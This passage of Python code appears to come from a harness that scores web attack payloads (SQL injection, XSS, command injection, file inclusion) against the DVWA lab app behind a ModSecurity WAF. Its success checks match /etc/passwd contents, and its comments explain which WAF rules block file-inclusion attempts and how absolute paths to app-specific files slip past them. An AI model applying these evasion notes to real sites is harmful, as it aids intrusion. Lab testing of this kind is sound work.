    # actually execute. Substring survival was previously being scored as a
    # confirmed "bypass" even though it wasn't real exploitation -- this
    # was caught after a rule got synthesized from exactly this kind of
    # payload and its regex matched literal entity-encoded gibberish
    # instead of anything a real attack would use.
    core = payload.strip()
    if core == "" or core not in body:
        return False
    return bool(_XSS_EXECUTABLE_RE.search(core))


def _cmdi_oracle(payload: str, body: str) -> bool:
    if re.search(r"uid=\d+.*gid=\d+", body):
        return True
    return "root:x:0:0" in body


_BASE64_BLOB_RE = re.compile(r"[A-Za-z0-9+/]{40,}={0,2}")


# README.md (line 3, verbatim: "Damn Vulnerable Web Application (DVWA) is a
# PHP/MariaDB web application that is damn vulnerable."), which the
# Dockerfile COPYs straight into the webroot (WORKDIR /var/www/html; COPY
# --chown=... . .) and .dockerignore does NOT exclude. Added as a second
# recognized target because /etc/passwd (the only target the oracle
# recognized before) turns out to be unconditionally blocked: it's
# phrase-matched post-decode by TWO independent CRS rules (930120 via
# lfi-os-files.data, 932160 via unix-shell.data -- confirmed via direct
# audit-log analysis, 100% block rate across 895 real transactions, no
# path-obfuscation technique evades either since both match on the decoded
# FILENAME, not the path syntax leading to it). README.md (and DVWA's other
# repo-root files -- CHANGELOG.md, COPYING.txt) are app-specific paths that
# don't appear in any of CRS's static "well-known sensitive file" lists, so
# they dodge that phrase-match entirely; reaching them via an absolute path
# (no "..") also dodges the two path-traversal-syntax rules (930100/930110),
# which key on the literal ".." sequence regardless of target file.
#
# IMPORTANT, found via a real false-positive in production data (payload
# 9262, run 20-ish -- a garbled non-functional payload that never even
# opened a file, per its own "Failed to open stream" PHP warning, yet got
# scored valid_exploit=1): the short brand name "Damn Vulnerable Web
# Application" is NOT unique to README.md's content -- it's DVWA's own UI
# chrome, appearing in every page's <title> tag and logo alt-text
# (confirmed via direct grep of the DVWA source) REGARDLESS of whether the
# include() actually succeeded. Matching on it made every single LFI
# payload "valid" by definition, since the WAF/DVWA error page carrying the
# PHP include() warning is itself full DVWA-chrome HTML. The marker below
# is deliberately the LONGER, full first-paragraph sentence, and
# specifically keeps "MariaDB" (not "MySQL") -- confirmed via grep that
# DVWA's own index.php/about.php page chrome contains an almost identical
# sentence but says "PHP/MySQL", never "PHP/MariaDB"; the full phrase below
# was verified to appear ONLY in README.md across the entire DVWA tree.
_LFI_ALT_TARGET_MARKERS = (
    "PHP/MariaDB web application that is damn vulnerable",
)


def _lfi_oracle(payload: str, body: str) -> bool:
    if "root:x:0:0" in body or "daemon:x:1:1" in body:
        return True
    if any(marker in body for marker in _LFI_ALT_TARGET_MARKERS):
        return True
    # php://filter/convert.base64-encode is a real, working LFI technique
    # (it's in this category's own few_shot/obfuscation_guide) but it
    # deliberately returns the target file's content BASE64-ENCODED, never
    # as plaintext -- specifically so the raw bytes never get interpreted
    # as executable PHP. A plaintext-only check like the one above can
    # NEVER validate this technique as successful even when it worked
    # perfectly, which was silently sinking this category's validity rate:
    # every payload following the guide's own suggested wrapper technique
    # was being scored as "didn't even work" regardless of whether it did.
    # So also scan for a base64-looking blob in the body and try decoding
    # it.
    for match in _BASE64_BLOB_RE.finditer(body):
        try:
            decoded = base64.b64decode(match.group(0), validate=False).decode("utf-8", "ignore")
        except Exception:
            continue
        if "root:x:0:0" in decoded or "daemon:x:1:1" in decoded:
            return True
        if any(marker in decoded for marker in _LFI_ALT_TARGET_MARKERS):
            return True
    return False


ORACLES = {
    "sqli": _sqli_oracle,
    "xss": _xss_oracle,
    "cmdi": _cmdi_oracle,
    "lfi": _lfi_oracle,
}


def is_waf_blocked(status_code: int, body: str) -> bool:
    """Heuristic for 'ModSecurity/CRS blocked this request'."""
    if status_code == 403:
        return True
    if not body:
        return False
    return (
        "The requested URL was rejected" in body
        or "Reference&#32;ID" in body
        or "Reference #" in body
    )
